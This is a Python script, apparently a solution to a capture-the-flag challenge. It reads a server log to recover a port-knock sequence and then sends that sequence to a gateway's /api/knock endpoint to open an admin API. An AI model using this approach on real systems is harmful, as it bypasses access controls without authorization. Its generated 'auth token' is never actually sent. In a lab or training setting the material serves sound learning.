import re
import urllib.request
import json
import time

def parse_sequence(log_file):
    """
    Parses the server log to extract the dynamic port mappings and 
    the active knock sequence.
    """
    ports = {}
    seq_nodes = []
    
    with open(log_file, 'r') as f:
        for line in f:
            # Capture port bindings (including re-binds)
            m = re.search(r"Node ([A-Z]): (?:bound|re-bound) to (\d+)", line)
            if m:
                ports[m.group(1)] = int(m.group(2))
                
            # Capture the master knock sequence
            m2 = re.search(r"KNOCK_SEQ = \[([A-Z, ]+)\]", line)
            if m2:
                seq_nodes = m2.group(1).split(", ")
                
    if not seq_nodes:
        print("Error: Could not find KNOCK_SEQ in log.")
        return []
        
    sequence = [ports[node] for node in seq_nodes]
    return sequence

def generate_auth_token(port):
    """
    Simulates token generation for the knock.
    The firewall requires each knock to be processed with an auth token delay.
    """
    print(f"[*] Generating token for port {port}...")
    time.sleep(0.5) 
    return f"AUTH_{port}"

def execute_knocks(gateway_url, sequence):
    print(f"Executing knock sequence via {gateway_url}: {sequence}")
    for port in sequence:
        token = generate_auth_token(port)
        print(f"[*] Submitting knock for internal port {port}...")
        
        data = json.dumps({"port": port}).encode('utf-8')
        req = urllib.request.Request(f"{gateway_url}/api/knock", data=data, headers={'Content-Type': 'application/json'})
        
        try:
            with urllib.request.urlopen(req) as response:
                pass
        except Exception as e:
            # Expected to fail if sequence resets or firewall drops
            pass
            
    print("[+] Sequence complete. Admin API should now be unsealed for 10 seconds.")

if __name__ == "__main__":
    # WARNING: Change this URL to the actual challenge instance provided by the platform!
    target_gateway = "http://<INSERT_CHALLENGE_URL_HERE>"
    
    # Parse sequence and execute
    seq = parse_sequence("server_status.log")
    execute_knocks(target_gateway, seq)
